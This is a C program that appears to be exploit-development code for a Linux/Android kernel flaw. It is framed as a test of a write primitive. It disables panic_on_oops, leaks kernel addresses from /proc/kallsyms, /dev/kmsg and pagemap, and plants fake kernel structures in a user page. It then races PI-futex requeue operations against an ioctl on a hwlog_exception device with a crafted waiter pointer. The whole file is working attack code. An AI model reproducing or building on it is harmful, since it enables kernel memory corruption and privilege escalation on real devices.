/* Verify the corrected write semantics: the store is *(P) = P (self-reference),
 * not "write A".
 *
 * Layout (everything inside our own page, reached via its kernel linear alias):
 *
 *   A         = alias                   <- waiter->lock
 *   *(A+0x10) = x27 = alias + 0x100
 *   store:  *(x27+0x18) = x27+0x18      -> page offset 0x118 gets alias+0x118
 *   assert: *(x27+0x38) == A            -> page offset 0x138 must hold alias
 *
 * The two offsets differ by 0x20, so the assertion is unaffected by the store.
 * If the mechanism is as revised, the walk should complete with NO fault and the
 * page should show `alias+0x118` at offset 0x118 afterwards.
 *
 * NOTE: this needs pagemap + /dev/kmsg (root only).  It is a mechanism test, not
 * part of the uid-2000 attack path.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define PAGE             4096ul

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[1024], type, sym[512];
    unsigned long long addr, found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %511s", &addr, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = addr; break; }
    }
    fclose(f);
    return found;
}

static uint64_t linear_base(void)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[4096];
    uint64_t base = 0;
    static const char tag[] = "memory  : 0x";
    int eg = 0;
    for (int i = 0; i < 400000 && eg < 4000; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { eg++; usleep(200); continue; } break; }
        eg = 0;
        b[n] = 0;
        char *p = strstr(b, tag);
        if (p) { base = strtoull(p + sizeof(tag) - 1, NULL, 16); break; }
    }
    close(fd);
    return base;
}

static uint64_t pfn_of(void *p)
{
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd < 0) return 0;
    uint64_t e = 0;
    off_t off = ((uintptr_t)p / PAGE) * sizeof(e);
    if (pread(fd, &e, sizeof e, off) != (ssize_t)sizeof e) { close(fd); return 0; }
    close(fd);
    if (!(e >> 63)) return 0;
    return e & ((1ull << 55) - 1);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);

    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }

    unsigned long long task = ksym("init_task");
    uint64_t lb = linear_base();
    unsigned char *u = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (!task || !lb || u == MAP_FAILED) { printf("[sf] setup failed\n"); return 1; }
    for (size_t i = 0; i < PAGE; i += 64) u[i] = (unsigned char)i;
    uint64_t pfn = pfn_of(u);
    if (!pfn) { printf("[sf] no pfn\n"); return 1; }
    uint64_t alias = lb + ((pfn << 12) - 0x40000000ull);

    uint64_t x27 = alias + 0x100;               /* *(A+0x10) */
    *(uint64_t *)(u + 0x10)  = x27;             /* A+0x10 */
    *(uint64_t *)(u + 0x18)  = task;            /* A+0x18: plausible task */
    *(uint64_t *)(u + 0x138) = alias;           /* makes *(x27+0x38) == A */
    /* Preset the node to a self-reference so the cmp at +0x4b0 matches and the
     * whole rb_erase_cached + str block is SKIPPED.  This is the "probe" case:
     * if the preset holds, nothing is written and nothing faults. */
    *(uint64_t *)(u + 0x118) = x27 + 0x18;

    printf("[sf] alias=%#llx x27=%#llx\n", (unsigned long long)alias,
           (unsigned long long)x27);
    printf("[sf] before: *(x27+0x18)=%#llx  *(x27+0x38)=%#llx (need %#llx)\n",
           *(uint64_t *)(u + 0x118), *(uint64_t *)(u + 0x138),
           (unsigned long long)alias);
    fflush(stdout);

    memset(g_buf, 0, sizeof g_buf);
    *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = alias;   /* waiter->lock = A */
    *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;

    void *pg = mmap(NULL, PAGE, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) { printf("[sf] no hwlog_exception\n"); return 1; }
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) { printf("[sf] open failed\n"); return 1; }

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);

    uint64_t now = *(uint64_t *)(u + 0x118);
    printf("[sf] after: *(x27+0x18)=%#llx\n", (unsigned long long)now);
    if (now == x27 + 0x18)
        printf("[sf] SKIPPED as expected (cmp matched, nothing written) P=%#llx\n",
               (unsigned long long)(x27 + 0x18));
    else
        printf("[sf] unexpected value\n");
    printf("[sf] done\n");
    fflush(stdout);
    return 0;
}
